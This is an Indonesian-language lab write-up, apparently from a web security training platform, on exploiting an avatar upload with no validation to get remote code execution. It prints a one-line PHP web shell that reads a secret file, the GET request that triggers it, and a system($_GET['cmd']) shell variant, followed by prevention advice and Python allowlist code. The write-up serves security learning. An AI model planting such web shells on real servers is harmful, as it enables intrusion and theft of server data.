# Remote code execution via web shell upload

**Topik:** File upload | **Level:** Apprentice | **Tanggal:** 2026-12-31

## Celahnya apa

Unrestricted file upload yang berujung ke Remote Code Execution (RCE). Fitur upload avatar tidak memvalidasi ekstensi, tipe MIME, maupun isi file, lalu menyimpannya di direktori publik yang mengeksekusi script PHP.

## Petunjuk awal

- Setelah login sebagai `wiener:peter`, halaman **My Account** memiliki fitur upload gambar avatar.
- File avatar yang diupload dapat diakses langsung melalui path publik `/files/avatars/<nama-file>`.

## Yang kucoba

| No | Percobaan | Hasil |
|----|-----------|-------|
| 1 | Buat file web shell [exploited.php](exploited.php) | File berisi kode PHP untuk membaca `/home/carlos/secret`. |
| 2 | Upload `exploited.php` lewat fitur upload avatar di `/my-account` | Upload berhasil tanpa penolakan validasi tipe file. |
| 3 | Akses `GET /files/avatars/exploited.php` | Server mengeksekusi PHP dan menampilkan isi `/home/carlos/secret`. |
| 4 | Submit secret yang didapat | Lab selesai. |

## Payload yang berhasil

File [exploited.php](exploited.php):

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

Pemicu eksekusi:

```http
GET /files/avatars/exploited.php HTTP/1.1
```

## Kenapa berhasil

1. Aplikasi tidak memvalidasi ekstensi maupun konten file yang diupload (allowlist tipe gambar tidak diterapkan).
2. Direktori penyimpanan `/files/avatars/` berada di dalam web root dan dikonfigurasi untuk menjalankan file `.php`, bukan menyajikannya sebagai file statis biasa.

## Dampak di dunia nyata

- **Remote Code Execution (RCE):** attacker bisa mengupload web shell (mis. `system($_GET['cmd'])`) untuk menjalankan perintah OS sewenang-wenang di server.
- **Kompromi penuh:** kebocoran source code, kredensial database, secret aplikasi, manipulasi data, hingga pengambilalihan server.

## Cara mencegah

- Validasi file dengan **allowlist ekstensi** (mis. `.jpg`, `.jpeg`, `.png`) dan verifikasi **magic bytes / konten asli gambar** (jangan percaya `Content-Type` header dari klien).
- **Rename file** secara acak (UUID) tanpa memakai nama asli dari user.
- Simpan file upload di **luar web root** atau object storage terpisah (S3/GCS), dan matikan eksekusi script (PHP/CGI) pada direktori upload.

```python
from pathlib import Path
from uuid import uuid4

ALLOWED_EXTS = {".jpg", ".jpeg", ".png"}


def validate_and_rename(filename: str) -> str:
    ext = Path(filename).suffix.lower()
    if ext not in ALLOWED_EXTS:
        raise ValueError("File type not allowed")
    # Tetap verifikasi magic bytes / re-encode gambar sebelum disimpan
    return f"{uuid4().hex}{ext}"
```

## Pelajaran

- **Hal baru:** Jika server menyimpan file upload di web root dengan eksekusi script aktif, satu celah validasi upload saja sudah cukup untuk mencapai RCE.
- **Yang akan kucek lebih dulu lain kali:** Setiap ada fitur upload (avatar, lampiran, dokumen), uji upload file ekstensi server-side (`.php`, `.jsp`, `.aspx`), lalu cari lokasi file disimpan dan cek apakah dieksekusi saat diakses lewat HTTP.
